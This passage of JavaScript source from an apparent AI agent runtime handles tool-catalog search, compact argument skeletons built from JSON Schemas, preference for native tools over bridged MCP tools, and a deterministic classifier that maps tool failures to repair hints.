    else argTypes[k] = 'any';
  }
  let callHint;
  if (loaded) callHint = 'direct';
  else if (item.bridged) callHint = 'tool_invoke_' + (item.tier || 'read');
  else callHint = 'tool_load';
  const state = loaded ? 'loaded' : (blockedReason ? 'blocked' : 'callable');
  return { requiredArgs: required, argTypes, callHint, state, ...(blockedReason ? { blockedReason } : {}) };
}

// 2026-10 代叫「叫得对」:把一个工具的 JSON Schema 压成一行参数骨架 —— `path*:string, mode?:a|b`(* 必填、? 可选)。
// 代叫不把完整说明书装进上下文,模型手里只有目录卡;骨架让它第一次就知道该传哪几个键、什么类型、哪些取值。
//   brief:目录卡用 —— 全部必填(至多 6 个)+ 至多 2 个可选,总长 ≤140 字符,超出的记成 …(+N);
//   full :代叫参数错时随错误递回(12 withToolArgsGuide)—— 至多 16 个,每个带 ≤60 字的用途说明。
// 认 pydantic 的可空写法(anyOf [T, null])、类型数组、$ref → $defs(FastMCP 的 Enum / 模型参数就是这么出的)、allOf 单包装、
// const;对象 / 数组只标 object / array<T>,不往里展开(展开就是把说明书搬回来了)。例外:对象数组列出最多 5 个键名 ——
// 走查里 array<object> 让人猜 items 里该写 from/to 还是 source/dest。
// 返回值:'none' = 明确没有参数(properties 是空对象,也没有 $ref / allOf / 额外键这些说不清的形状);
//         ''     = 这份 schema 压不成骨架(根上是 $ref / allOf / 自由对象 / 没给)—— 调用方不加 args / argsGuide,不拿「无参」误导模型。
const TOOL_ARGS_BRIEF_CHARS = 140;
const TOOL_ARG_ENUM_VALUE_CHARS = 24;
function toolArgsResolveRef(p, root, depth) {
  let cur = p;
  for (let i = 0; i < 4 && cur && typeof cur === 'object'; i += 1) {
    if (typeof cur.$ref === 'string') {
      const m = /^#\/(\$defs|definitions)\/(.+)$/.exec(cur.$ref);
      const defs = m && root && root[m[1]];
      const next = defs && typeof defs === 'object' ? defs[m[2]] : null;
      if (!next) return cur;
      cur = next; continue;
    }
    if (Array.isArray(cur.allOf) && cur.allOf.length === 1 && !cur.type && !cur.enum) { cur = cur.allOf[0]; continue; }
    break;
  }
  return depth > 6 ? null : cur;
}
function toolArgEnumText(values) {
  const shown = values.slice(0, 5).map(v => {
    const s = (v !== null && typeof v === 'object') ? JSON.stringify(v) : String(v);
    return s.length > TOOL_ARG_ENUM_VALUE_CHARS ? s.slice(0, TOOL_ARG_ENUM_VALUE_CHARS) + '…' : s;
  });
  return shown.join('|') + (values.length > 5 ? '|…' : '');
}
function toolArgTypeText(p0, root, depth = 0) {
  const p = toolArgsResolveRef(p0, root, depth);
  if (!p || typeof p !== 'object' || depth > 6) return 'any';
  if (Array.isArray(p.enum) && p.enum.length) return toolArgEnumText(p.enum);
  if (Object.prototype.hasOwnProperty.call(p, 'const')) return toolArgEnumText([p.const]);
  const alts = Array.isArray(p.anyOf) ? p.anyOf : (Array.isArray(p.oneOf) ? p.oneOf : null);
  if (alts && !p.type) {
    const nonNull = alts.filter(a => a && typeof a === 'object' && a.type !== 'null');
    const texts = [...new Set(nonNull.map(a => toolArgTypeText(a, root, depth + 1)))];
    return texts.length ? texts.join('/') : 'any';
  }
  let t = p.type;
  if (Array.isArray(t)) { t = t.filter(x => x !== 'null'); t = t.length === 1 ? t[0] : t.join('/'); }
  if (t === 'array') {
    const row = toolArgsResolveRef(p.items, root, depth), keys = row && row.properties ? Object.keys(row.properties) : [];
    const must = Array.isArray(row && row.required) ? row.required : [];
    if (keys.length && keys.length <= 5) return `array<{${keys.map(k => k + (must.includes(k) ? '*' : '')).join(',')}}>`;
    const it = (p.items && typeof p.items === 'object' && !Array.isArray(p.items)) ? toolArgTypeText(p.items, root, depth + 1) : 'any';
    return it !== 'any' ? `array<${it}>` : 'array';
  }
  return (typeof t === 'string' && t) ? t : 'any';
}
function toolArgsSkeleton(schema0, mode) {
  const full = mode === 'full';
  const schema = toolArgsResolveRef(schema0, schema0, 0);
  if (!schema || typeof schema !== 'object') return '';
  const props = (schema.properties && typeof schema.properties === 'object' && !Array.isArray(schema.properties)) ? schema.properties : null;
  const names = props ? Object.keys(props) : [];
  if (!names.length) {
    const opaque = !props || schema.$ref || schema.allOf || schema.anyOf || schema.oneOf || (schema.additionalProperties && schema.additionalProperties !== false);
    return opaque ? '' : 'none';
  }
  const required = new Set((Array.isArray(schema.required) ? schema.required : []).filter(k => Object.prototype.hasOwnProperty.call(props, k)));
  const req = names.filter(n => required.has(n));
  const opt = names.filter(n => !required.has(n));
  const part = n => {
    const p = props[n] || {};
    let s = `${n}${required.has(n) ? '*' : '?'}:${toolArgTypeText(p, schema0)}`;
    if (full) {
      const d = String((toolArgsResolveRef(p, schema0, 0) || {}).description || p.description || '').replace(/\s+/g, ' ').trim();
      if (d) s += ` — ${d.length > 60 ? d.slice(0, 60) + '…' : d}`;
    }
    return s;
  };
  // 尾注:没列出来的个数,其中有必填时点明 —— 「…(+5, 3 required)」,模型就知道该去要完整说明而不是当它们可有可无。
  const tail = shownNames => {
    const hidden = names.filter(n => !shownNames.includes(n));
    if (!hidden.length) return '';
    const hiddenReq = hidden.filter(n => required.has(n)).length;
    return `…(+${hidden.length}${hiddenReq ? `, ${hiddenReq} required` : ''})`;
  };
  if (full) {
    const pick = req.concat(opt).slice(0, 16);
    const t = tail(pick);
    return pick.map(part).join('; ') + (t ? `; ${t}` : '');
  }
  // brief:必填在前、可选至多 2 个;总长(含尾注)守住 140 —— 只有第一个参数本身就超长时例外(参数名不能截,模型要原样传)。
  const order = req.slice(0, 6).concat(opt.slice(0, 2));
  const kept = [];
  for (const n of order) {
    const next = kept.concat(n);
    const t = tail(next);
    const text = next.map(part).join(', ') + (t ? `, ${t}` : '');
    if (kept.length && text.length > TOOL_ARGS_BRIEF_CHARS) break;
    kept.push(n);
  }
  const t = tail(kept);
  return kept.map(part).join(', ') + (t ? `, ${t}` : '');
}
// 检索结果统一出口:还没装进工具表的命中带上参数骨架(args)。已装的不带 —— 它的完整说明书本来就在工具表里。
// opts.loadedNames 只有模型服务商回合给(09 的 toolLoading.search);MCP / CLI 路径不知道 CLI 手里有什么,一律带。
// 与 metaToolHintsV1(requiredArgs / callHint / 待办去重)无关:那个开关仍管它自己那几样,这里默认开。
// 61-B1:排在最前的 3 个未装载命中给 full 骨架(全部参数 + 用途说明),其余仍是 brief。真机里 brief 有 41% 被截成「…(+N)」,
// 模型要么多一轮 tool_load、要么猜参数代叫;最可能被选中的那几个直接给全,文本落在 tool_result 里,不动工具表(缓存中性)。
const TOOL_SEARCH_FULL_ARGS_TOP = 3;
function withToolArgSkeletons(result, catalog, opts) {
  if (!result || !Array.isArray(result.matches) || !result.matches.length) return result;
  const loaded = (opts && opts.loadedNames instanceof Set) ? opts.loadedNames : null;
  const byName = new Map((catalog || []).map(x => [x && x.name, x]));
  let fullLeft = TOOL_SEARCH_FULL_ARGS_TOP;
  const matches = result.matches.map(m => {
    if (!m || m.args !== undefined || (loaded && loaded.has(m.name))) return m;
    const item = byName.get(m.name);
    const params = item && item.tool && item.tool.function && item.tool.function.parameters;
    const full = fullLeft > 0;
    const args = toolArgsSkeleton(params, full ? 'full' : 'brief');
    if (!args) return m;   // 压不成骨架的(根上是 $ref / 自由对象)不加,别拿「无参」误导
    if (full) fullLeft -= 1;
    return { ...m, args };
  });
  return { ...result, matches };
}
// 61-B3:桌面 MCP 里与内置工具同一件事的桥接工具(按桥接裸名)。只做目录标注:对应的内置工具在本回合目录里时,命中卡带
// preferred、排到同批未遮蔽项之后。不隐藏、不改 tier / 闸 / 分发 —— 桥接版有内置没有的能力(追加写、目录级 move/copy、
// cmd.exe 语义),模型确有需要时照样能用。内置版受工作区边界与写前检查点保护,这是首选的理由。
const BRIDGED_SHADOWED_BY_NATIVE = Object.freeze({
  read_file: 'file_read', write_file: 'file_write', edit_file: 'file_edit',
  delete_file: 'file_delete', move_file: 'file_move', copy_file: 'file_copy',
  list_directory: 'file_list', fetch: 'web_fetch', run_command: 'powershell_run',
});
function bridgedShadowNative(item, nativeNames) {
  if (!item || !item.bridged) return '';
  const raw = String(item.name || '').split('__').pop();
  const native = Object.prototype.hasOwnProperty.call(BRIDGED_SHADOWED_BY_NATIVE, raw) ? BRIDGED_SHADOWED_BY_NATIVE[raw] : '';
  return native && nativeNames.has(native) ? native : '';
}
function withShadowedBridgeHints(result, catalog) {
  if (!result || !Array.isArray(result.matches) || !result.matches.length) return result;
  const nativeNames = new Set((catalog || []).filter(x => x && !x.bridged).map(x => x.name));
  const byName = new Map((catalog || []).map(x => [x && x.name, x]));
  let any = false;
  const tagged = result.matches.map(m => {
    const native = m && bridgedShadowNative(byName.get(m.name), nativeNames);
    if (!native) return m;
    any = true;
    return { ...m, preferred: native };
  });
  if (!any) return result;
  // 稳定分区:同一批命中里未遮蔽的在前,被遮蔽的桥接项挪到后面(只在已截好的 Top-K 内重排,不动两套排序本身)。
  return { ...result, matches: tagged.filter(m => !m || !m.preferred).concat(tagged.filter(m => m && m.preferred)) };
}
// 61-A4:零命中不再只回一张空表 —— 模型分不清「措辞没对上」和「真没有这类工具」,于是换着说法连搜(真机搜「撤销/回滚」)。
const TOOL_SEARCH_EMPTY_NOTE = 'No dedicated tool matched. Try other capability words (Chinese or English) or browse with list_tools {pack}; if nothing fits, do it with the general tools you already have (e.g. powershell_run / script_run when available) or tell the user it is not supported.';
function searchToolCatalog(catalog, args, config, opts) {
  // 「select:名字,名字」是别处常见的点名写法:这里也按点名办,不拿去模糊匹配(修前会回一串不相干的工具)。
  const named = /^\s*select:\s*(.+)$/i.exec(String(args && args.query || ''));
  if (named) {
    const wanted = named[1].split(/[,\s]+/).filter(Boolean);
    const picked = wanted.map(name => catalog.find(item => item.name === name)).filter(Boolean);
    const missing = wanted.filter(name => !picked.some(item => item.name === name));
    if (picked.length) {
      const ranked = picked.map(item => rankToolCatalog([item], { query: item.name, limit: 1 }, config, { ...(opts || {}), forceV1: true }));
      const matches = ranked.flatMap(r => (Array.isArray(r.matches) ? r.matches : []));
      const result = withToolArgSkeletons({ ...ranked[0], query: args.query, matches, packs: packDescriptionsFor(matches) }, catalog, opts);
      return missing.length ? { ...result, notFound: missing } : result;
    }
    args = { ...args, query: wanted.join(' ') };
  }
  const q = normalizeToolSearchText(args && args.query || '');
  // New media/background entry points must remain discoverable when legacy retrieval is selected.
  // Ordinary file/tool queries still honor runtimeToolRetrievalV1 (including shadow-only comparisons).
  const mediaQuery = ['读取图片', '查看图像', '看图', '视觉输入', '读取文档', '读取PDF', 'read image', 'view image', 'view image vision', 'vision']
    .some(alias => normalizeToolSearchText(alias) === q);
  const workflowQuery = ['motion_search', 'motion_build', 'media_generate', 'audio_inspect', 'media_probe', 'code_check', 'acceptance_report', 'shell_start', 'shell_poll', 'shell_kill']
    .some(name => TOOL_RETRIEVAL_HINTS[name].aliases.some(alias => normalizeToolSearchText(alias) === q));
  if (q && (mediaQuery || workflowQuery)) opts = { ...(opts || {}), forceV1: true };
  // 先分区再给骨架:full 骨架的 3 个名额先给未遮蔽项(被遮蔽的桥接项已挪到后面)。
  const result = withToolArgSkeletons(withShadowedBridgeHints(rankToolCatalog(catalog, args, config, opts), catalog), catalog, opts);
  if (result && Array.isArray(result.matches)) {
    for (const match of result.matches) {
      if (/^shell_(?:start|send|poll|kill|list)$/.test(match.name)) match.availability = 'Native provider turns only; CLI/MCP engines use their own background-command tools.';
    }
    if (args && args.view === 'matrix') result.capabilityMatrix = result.matches.map(m => ({ tool: m.name, pack: m.pack, tier: m.tier,
      modality: m.name.startsWith('motion_') ? 'motion' : m.name === 'media_generate' ? 'video/audio' : m.name === 'file_read' ? 'text/image/document' : /^audio_/.test(m.name) ? 'audio' : /^shell_/.test(m.name) ? 'background process' : m.name === 'code_check' ? 'code' : m.name === 'acceptance_report' ? 'verification' : 'other',
      ...(m.availability ? { availability: m.availability } : {}) }));
  }
  if (result && Array.isArray(result.matches) && !result.matches.length && String(args && args.query || '').trim()) return { ...result, note: TOOL_SEARCH_EMPTY_NOTE };
  return result;
}

function rankToolCatalog(catalog, args, config, opts) {
  const query = String(args && args.query || '');
  // limit ≤ 0 / 非数字一律回默认(修前 0 → 默认、-5 → 1,同一参数两种口径)。
  const limitNum = Number(args && args.limit);
  const limit = limitNum > 0 ? Math.min(20, Math.max(1, limitNum)) : 8;
  const forceV1 = !!(opts && opts.forceV1);
  if ((!config || config.runtimeToolRetrievalV1 !== true) && !forceV1) {
    const legacySearch = () => legacyToolCatalogSearch(catalog, query, limit, Math.max(1, Number(opts && opts.legacyNameBoost) || 1));
    // 带汉字的查询不走子串匹配:中文不分词,整段说法只能原样撞上描述里的同一串字 —— 撞上的多半是噪声(「截图」只撞上
    // set_clipboard_image 描述里的「截图了一张图」),还挡掉了下面的别名排序。这类查询直接用带别名/能力词的分词排序。
    const legacy = /\p{Script=Han}/u.test(query) ? null : legacySearch();
    // 子串匹配零命中(或上面跳过了它)时,退到分词排序再试一次,而不是交回空表让模型以为没有这个工具。
    // 只交得分 > 0 的:单个汉字(「删」)切不出词,分词排序会把整张目录按 0 分垫满;一个都没得分就照旧交子串匹配的结果。
    // 不含汉字且有命中时排序与修前一致(出口另加 args 骨架,见上)。注:shadow 对比(compareToolRetrievalShadow)对这类查询是 v1 比 v1,恒一致。
    if (query.trim() && (!legacy || (Array.isArray(legacy.matches) && legacy.matches.length === 0))) {
      const v1 = rankToolCatalog(catalog, args, config, { ...(opts || {}), forceV1: true });
      const hits = (Array.isArray(v1.matches) ? v1.matches : []).filter(m => m.score > 0);
      if (hits.length) return { ...v1, matches: hits, packs: packDescriptionsFor(hits), fallback: 'alias_ranker' };
    }
    return legacy || legacySearch();
  }
  const startedAt = Date.now();
  const qNorm = normalizeToolSearchText(query);
  const qTokens = [...new Set(tokenizeToolSearchText(query))];
  const docs = (catalog || []).map(item => {
    const fields = {
      name: tokenizeToolSearchText(item.name),
      aliases: tokenizeToolSearchText((item.aliases || []).join(' ')),
      capabilities: tokenizeToolSearchText((item.capabilities || []).join(' ')),
      parameters: tokenizeToolSearchText(item.parameterText || ''),
      description: tokenizeToolSearchText(item.description || ''),
      pack: tokenizeToolSearchText(item.pack || ''),
    };
    const all = new Set(Object.values(fields).flat());
    return { item, fields, all };
  });
  const df = new Map();
  for (const token of qTokens) df.set(token, docs.reduce((n, d) => n + (d.all.has(token) ? 1 : 0), 0));
  const weights = { name: 9, aliases: 7, capabilities: 6, parameters: 3, description: 2, pack: 2 };
  const ranked = docs.map(doc => {
    const components = {}; const matchedOn = new Set(); let score = 0;
    const itemNameNorm = normalizeToolSearchText(doc.item.name);
    if (qNorm && (qNorm === itemNameNorm || qNorm === String(doc.item.name || '').toLowerCase())) { components.exactName = 100; score += 100; matchedOn.add('exact_name'); }
    // 整句别名:互相包含 +14;一字不差 +24(「截图」是 screenshot 的叫法,只是 browser_screenshot 叫法的一部分)。
    let aliasPhrase = 0;
    for (const alias of doc.item.aliases || []) {
      const a = normalizeToolSearchText(alias);
      if (!qNorm || !a) continue;
      if (qNorm === a) { aliasPhrase = 24; break; }
      if (!aliasPhrase && (qNorm.includes(a) || a.includes(qNorm))) aliasPhrase = 14;
    }
    if (aliasPhrase) { components.aliasPhrase = aliasPhrase; score += aliasPhrase; matchedOn.add('alias'); }
    for (const [field, tokens] of Object.entries(doc.fields)) {
      const set = new Set(tokens); let subtotal = 0;
      for (const token of qTokens) {
        if (!set.has(token)) continue;
        const freq = Math.max(1, df.get(token) || 1);
        const idf = Math.log(1 + (docs.length + 1) / freq);
        subtotal += weights[field] * idf;
      }
      if (subtotal > 0) { components[field] = Number(subtotal.toFixed(3)); score += subtotal; matchedOn.add(field); }
    }
    return { doc, score, components, matchedOn: [...matchedOn] };
  }).filter(r => !qTokens.length || r.score > 0)
    // 同分时原生工具排在桥接工具前面(ACC 的 read_file 与原生 file_read 同叫「读取文件」时,原生的有工作区护栏、不用代理)。
    .sort((a, b) => b.score - a.score || (a.doc.item.bridged ? 1 : 0) - (b.doc.item.bridged ? 1 : 0) || a.doc.item.name.localeCompare(b.doc.item.name)).slice(0, limit);
  const loadedNames = opts && opts.loadedNames instanceof Set ? opts.loadedNames : null;
  const matches = ranked.map(r => {
    const x = r.doc.item; const blockedReason = runtimeToolBlockedReason(x, config);
    return {
      name: x.name, pack: x.pack, tier: x.tier, description: x.description,
      score: Number(r.score.toFixed(3)), matchedOn: r.matchedOn,
      loaded: loadedNames ? loadedNames.has(x.name) : undefined,
      blockedReason: blockedReason || undefined,
    };
  });
  return {
    ok: true, query, retrievalVersion: 'deterministic-v1',
    queryHash: crypto.createHmac('sha256', RUNTIME_TELEMETRY_KEY).update(qNorm).digest('hex').slice(0, 16),
    elapsedMs: Date.now() - startedAt,
    matches,
    packs: packDescriptionsFor(matches),
  };
}

function compareToolRetrievalShadow(baseline, candidate) {
  const baselineNames = Array.isArray(baseline && baseline.matches) ? baseline.matches.slice(0, 5).map(x => x.name) : [];
  const candidateNames = Array.isArray(candidate && candidate.matches) ? candidate.matches.slice(0, 5).map(x => x.name) : [];
  const candidateSet = new Set(candidateNames);
  const overlap = baselineNames.filter(name => candidateSet.has(name)).length;
  const denominator = Math.max(1, Math.min(5, Math.max(baselineNames.length, candidateNames.length)));
  return {
    retrievalVersion: candidate && candidate.retrievalVersion || 'deterministic-v1',
    queryHash: candidate && candidate.queryHash || '',
    baselineResultCount: Array.isArray(baseline && baseline.matches) ? baseline.matches.length : 0,
    candidateResultCount: Array.isArray(candidate && candidate.matches) ? candidate.matches.length : 0,
    baselineTopTools: baselineNames,
    candidateTopTools: candidateNames,
    top1Changed: (baselineNames[0] || '') !== (candidateNames[0] || ''),
    overlapAt5: Number((overlap / denominator).toFixed(3)),
    elapsedMs: Number(candidate && candidate.elapsedMs) || 0,
  };
}

// 20-F1 data gate: deterministic, read-only failure taxonomy. The caller may emit/log this result, but this
// function intentionally contains no retry or repair path. That keeps telemetry deployable before the local
// sample proves a bounded recovery loop is worth building.
//
// v2 is driven by real shadow shapes, not synthetic wording alone. Native process tools report failures through
// structured fields (`timedOut`, `interrupted`, `code`, `stderr`) while guards often use `hint`; v1 only read
// error/message/detail, which collapsed almost every real process failure into `unknown`. These fields are used
// in-memory for deterministic classification and the HMAC evidence fingerprint only. Raw stderr/hints are never
// returned or logged by this function.
//
// v3 (2026-10) closes the network/policy gap v2 left. A real-machine replay of 52 failures still had 28 (54%) in
// `unknown` because v2 never read the STRUCTURED envelope the tools actually emit: `failClass` (web_fetch /
// http_request / http_download / web_search: dns|connect|proxy|reset|tls|timeout|aborted|http|network…), a numeric
// `statusCode`, `blocked` (SSRF / redirect guard), `argsInvalid` (truncated model arguments), `disposition`
// (plan_refused / args_invalid) and identifier-shaped codes carried in `code` or — for steward tools — in `error`
// (`not_found`, `budget_exceeded`…). It also had one false positive: web_fetch's "网站拒绝了请求(HTTP 403,可能反爬)"
// matched /拒绝/ and became permission_denied/request_authority although no user grant can help (a remote refusal is
// remote_blocked). v3 reads those fields first and keeps the text rules as the fallback. Rules are anchored to exact
// tokens / numeric statuses / error-or-message text — never to stderr or hints — so unrelated output that merely
// mentions "blocked" or "captcha" is not reclassified. The mutating-tool safety branch below still runs before every
// other rule, and nothing here retries or repairs anything.
const RUNTIME_FAILURE_CLASSIFIER_VERSION = 'deterministic-v3';
// failClass values (11-native-tools classifyFetchError / httpGetGuarded / web_search) that describe a broken
// transport: the request may or may not have reached the remote end. A mutating tool is therefore
// side_effect_unknown; a read tool is transient. (`dns` and `tls` fail before any request byte is sent and are
// handled separately; `aborted` is a user/steer interrupt, not a fault.)
const RUNTIME_FAILCLASS_TRANSPORT = new Set(['reset', 'connect', 'proxy', 'timeout', 'network']);
// Exact code / error tokens (lower-case) emitted by the native, proxy and steward tools. Equality only, no substring.
const RUNTIME_CODE_INVALID_ARGUMENTS = new Set(['invalid-arguments', 'invalid_args', 'invalid_request', 'invalid_target', 'invalid_ref', 'bad_path', 'bad_pattern', 'tier-mismatch']);
const RUNTIME_CODE_NOT_FOUND = new Set(['not_found', 'not_in_artifacts']);
const RUNTIME_CODE_BUDGET = new Set(['budget_exceeded', 'quota_exceeded']);
function classifyRuntimeToolFailure(toolName, result, meta) {
  if (!result || typeof result !== 'object' || result.ok === true || (result.ok !== false && !result.error)) return null;
  const disposition = String(meta && meta.disposition || 'executed');
  const tier = String(meta && meta.tier || 'read');
  const code = String(result.code == null ? '' : result.code).trim();
  const text = [result.errorClass, code, result.statusCode, result.error, result.message, result.detail, result.hint, result.stderr]
    .map(value => String(value == null ? '' : value).slice(0, 4000)).join(' ').slice(0, 12000);
  // v3 structured signals. `primary` is the tool's own error wording only (never stderr/hint), used by the anchored
  // text rules; the steward tools put their identifier-shaped code in `error` (`{ok:false, error:'not_found', message}`).
  const primary = [result.error, result.message, result.detail].map(value => String(value == null ? '' : value).slice(0, 2000)).join(' ');
  const failClass = String(result.failClass == null ? '' : result.failClass).trim().toLowerCase().slice(0, 24);
  const statusNum = Number(result.statusCode);
  const httpStatus = Number.isInteger(statusNum) ? statusNum : 0;
  const errToken = typeof result.error === 'string' && /^[a-z][a-z0-9_-]{2,40}$/i.test(result.error.trim()) ? result.error.trim().toLowerCase() : '';
  const tokenIs = tokens => tokens.has(code.toLowerCase()) || tokens.has(errToken);
  const mutating = tier !== 'read';
  const timedOut = result.timedOut === true || /timeout|timed out|etimedout|连接.{0,6}超时|超时/i.test(text);
  const interrupted = result.interrupted === true || result.steerInterrupted === true || failClass === 'aborted' || /interrupted by user steer|用户插话中断|因用户.{0,8}中断/i.test(text);
  // `request error` / `response error` is the fallback Node socket error with an empty message (11-native-tools): a
  // connection-level failure whose cause the tool could not name.
  const bareSocketError = /^(?:request|response) error$/i.test(String(result.error == null ? '' : result.error).trim());
  const transportFailure = RUNTIME_FAILCLASS_TRANSPORT.has(failClass) || (failClass === 'dns' && /当前疑似离线/.test(text)) || bareSocketError
    || httpStatus === 408 || httpStatus === 500;   // 429/502/503/504 are already matched by the text rule below (v2)
  const transientTransport = timedOut || transportFailure || /econnreset|eai_again|econnrefused|enotfound|socket hang up|network error|connection (?:error|reset|refused|timeout)|remote host closed|\b429\b|\b50[234]\b|temporar|连接.{0,6}(重置|断开)|临时.{0,6}(错误|不可用)/i.test(text);
  const mutatingAmbiguity = transientTransport || interrupted || /operation aborted|effect unknown|outcome unknown|执行结果未知|副作用未知/i.test(text);
  const nonzeroExit = /^-?\d+$/.test(code) && Number(code) !== 0;
  // A process result (non-zero exit or stderr) is the program's own output: its text must not be mistaken for a
  // tool-level HTTP/ENOENT/captcha signal.
  const processResult = nonzeroExit || (typeof result.stderr === 'string' && result.stderr.trim() !== '');
  const urlShapeRejected = /URL 无法解析|仅允许 http\/https 协议|url must start with http/i.test(primary);
  const planRefused = disposition === 'plan_refused' || /计划模式.{0,8}请先提交|请先提交\s*PLAN\s*:/i.test(primary);
  const budgetExhausted = tokenIs(RUNTIME_CODE_BUDGET) || /read budget exhausted|quota exhausted for this/i.test(primary);
  const guardBlocked = (typeof result.blocked === 'string' && result.blocked.trim() !== '') || failClass === 'blocked';
  const remoteRefused = !processResult && ((httpStatus === 401 || httpStatus === 403 || httpStatus === 451) || failClass === 'tls'
    || (guardBlocked && !urlShapeRejected)
    || /网站拒绝了请求|反爬|人机验证|验证码|\bcaptcha\b|\bcloudflare\b|just a moment|are you (?:a )?(?:human|robot)|bot (?:detection|protection|challenge)/i.test(primary));
  const pageOrHostMissing = !processResult && (httpStatus === 404 || httpStatus === 410 || failClass === 'dns' || /\benoent\b|no such file or directory/i.test(text));
  let failureClass = 'unknown', recoverableHint = false, allowedRepair = 'diagnose_only';
  // A mutating call that timed out/lost transport/was interrupted may already have changed state. This safety
  // branch intentionally precedes every "repairable" text rule: never turn an ambiguous edit/exec into retry_once.
  if (mutating && (mutatingAmbiguity || disposition === 'steer_skipped')) {
    failureClass = 'side_effect_unknown'; allowedRepair = 'stop_for_effect_check';
  } else if (!mutating && transientTransport) {
    failureClass = 'transient_read'; recoverableHint = true; allowedRepair = 'retry_once';
  } else if (code === 'not-allowed' || /应用内部数据|已禁止文件工具访问|检测到脚本.{0,50}office|office.{0,40}工具层强制|请改用现成工具|use (?:a )?supported tool/i.test(text)) {
    failureClass = 'policy_blocked'; recoverableHint = true; allowedRepair = 'use_supported_tool';
  } else if (planRefused) {
    // Plan mode refuses every non-discovery tool until a `PLAN:` message is submitted: the way out is to plan, not to retry.
    failureClass = 'policy_blocked'; recoverableHint = true; allowedRepair = 'replan';
  } else if (budgetExhausted) {
    // Per-visit / per-turn read budgets and quotas say "answer from what you have instead of retrying": nothing to repair.
    failureClass = 'policy_blocked';
  } else if (remoteRefused) {
    // Must precede permission_denied: "网站拒绝了请求(HTTP 403)" contains 拒绝 but no user grant can help. 401/403/451,
    // anti-bot/captcha wording, TLS failure, and the SSRF / redirect guard are all "this source is unusable for us".
    failureClass = 'remote_blocked'; recoverableHint = true; allowedRepair = 'use_alternative_source';
  } else if (/permission|denied|拒绝|拒绝授权|无权限|not allowed|blocked by permission/i.test(text)) {
    failureClass = 'permission_denied'; allowedRepair = 'request_authority';
  } else if (/old[_ ]?text.{0,24}(not found|missing|匹配.{0,8}(?:0|不到)|未找到)|找不到.{0,16}old[_ ]?text|expected text.{0,16}not found/i.test(text) || code === 'ambiguous') {
    // `ambiguous` = file_edit's oldText matches several places: re-read and give a longer, unique anchor.
    failureClass = 'edit_conflict'; recoverableHint = true; allowedRepair = 'refresh_then_modify';
  } else if (result.argsInvalid === true || disposition === 'args_invalid' || tokenIs(RUNTIME_CODE_INVALID_ARGUMENTS) || urlShapeRejected
    || /参数不是完整的 JSON 对象|工具调用参数被截断|control-plane tools cannot be invoked through a proxy|risk tier mismatch|tier mismatch \(bridged recheck\)/i.test(primary)
    || /invalid.{0,20}(argument|parameter|input)|schema.{0,20}(fail|invalid)|required.{0,20}(property|field)|\b[a-z_][\w.-]*\s+is\s+required\b|参数.{0,12}(错误|无效|缺少)|缺少.{0,8}(参数|字段)|unexpected.{0,8}(argument|field)/i.test(text)) {
    failureClass = 'invalid_arguments'; recoverableHint = true; allowedRepair = 'modify_arguments';
  } else if (/unknown\s+(?:shell|session|resource)(?:id)?|(?:shell|session|resource).{0,20}(?:not found|missing|不存在|已结束)|未知\s*(?:shellid|会话|资源)/i.test(text)
    || tokenIs(RUNTIME_CODE_NOT_FOUND) || pageOrHostMissing) {
    // Handles that expired, files/artifacts/observations that are gone (`not_found`, `not_in_artifacts`, ENOENT),
    // HTTP 404/410 and a DNS name that does not resolve. (A DNS failure that looks transient — EAI_AGAIN or the
    // "疑似离线" probe hint — was already taken by the transport branches above.)
    failureClass = 'resource_not_found'; recoverableHint = true; allowedRepair = 'reacquire_resource';
  } else if (/unknown tool|tool not found|connector.{0,16}(offline|unavailable)|mcp server.{0,20}not available|工具.{0,8}(不存在|不可用)/i.test(text)) {
    failureClass = 'tool_unavailable'; recoverableHint = true; allowedRepair = 'retrieve_alternative_tool';
  } else if (result.loopAborted || disposition === 'loop_refused' || /no.?progress|semantic.?stall|死循环|无新(信息|进展)|相同工具调用/i.test(text)) {
    failureClass = 'no_progress'; recoverableHint = true; allowedRepair = 'replan';
  } else if (/verification|quality gate|coverage|evidence_missing|gate_(rejected|uncovered|unverified)|校验失败|验证失败|质量门/i.test(text)) {
    failureClass = 'verification_failed'; recoverableHint = true; allowedRepair = 'repair_then_verify';
  } else if (nonzeroExit || /traceback \(most recent call last\)|syntaxerror|parsererror|commandnotfoundexception|referenceerror|typeerror|uncaught exception/i.test(text)) {
    failureClass = 'execution_failed'; recoverableHint = true; allowedRepair = 'inspect_error_then_modify';
  }
  return {
    classifierVersion: RUNTIME_FAILURE_CLASSIFIER_VERSION,
    failureClass, recoverableHint, allowedRepair, deterministic: true,
    tier, disposition,
    evidenceHash: crypto.createHmac('sha256', RUNTIME_TELEMETRY_KEY).update(String(toolName || '') + '\0' + text).digest('hex').slice(0, 16),
  };
}

function listCompactTools(catalog, args) {
  const pack = String(args && args.pack || '').trim();
  const cursor = Math.max(0, Math.floor(Number(args && args.cursor) || 0));
  const limitNum = Math.floor(Number(args && args.limit));   // ≤ 0 / 非数字回默认 200(与 tool_search 同口径)
  const limit = limitNum > 0 ? Math.min(200, limitNum) : 200;
  const available = (catalog || []).filter(x => !pack || x.pack === pack)
    .slice().sort((a, b) => a.pack.localeCompare(b.pack) || a.name.localeCompare(b.name));
  const page = available.slice(cursor, cursor + limit);
  const groups = {};
  // 61-B2:代叫要选对 tool_invoke_<tier>,修前 tier 只有 tool_search 给。这里只列非 read 的名字(read 是多数,省 token)。
  const tiers = {};
  for (const item of page) {
    if (!groups[item.pack]) groups[item.pack] = [];
    groups[item.pack].push(item.name);
    if (item.tier && item.tier !== 'read') (tiers[item.tier] || (tiers[item.tier] = [])).push(item.name);
  }
  const nextCursor = cursor + page.length < available.length ? cursor + page.length : null;
  return {
    ok: true, pack: pack || null, total: available.length, cursor, count: page.length, nextCursor,
    groups, tiers, availablePacks: Object.keys(TOOL_PACK_DESCRIPTIONS), packs: TOOL_PACK_DESCRIPTIONS,   // 包说明全表只在这里给(tool_search 只带命中的包)
    next: nextCursor === null ? 'Use tool_search with a capability or exact name for descriptions and risk tiers.' : `Call list_tools again with cursor ${nextCursor}.`,
  };
}

// 106 #1 G2(21-E4 §7.2): 会话级 schema 冻结表 —— appendOnlyToolSchemasV1 开时按 session 冻结
// tools 顺序,之后只追加不重排(探针 S5: 中间插入全前缀命中归零,尾部追加保留 ~77%)。
// 进程内 Map 不持久化:重启后按当次分类重建(等价于新会话的首建冻结),条目变化才记录。
// 上限 200 会话防常驻内存增长,淘汰最久未触碰。
const toolSchemaFreezeBySessionMap = new Map();
function toolSchemaFreezeFor(freezeKey) {
  let freeze = toolSchemaFreezeBySessionMap.get(freezeKey);
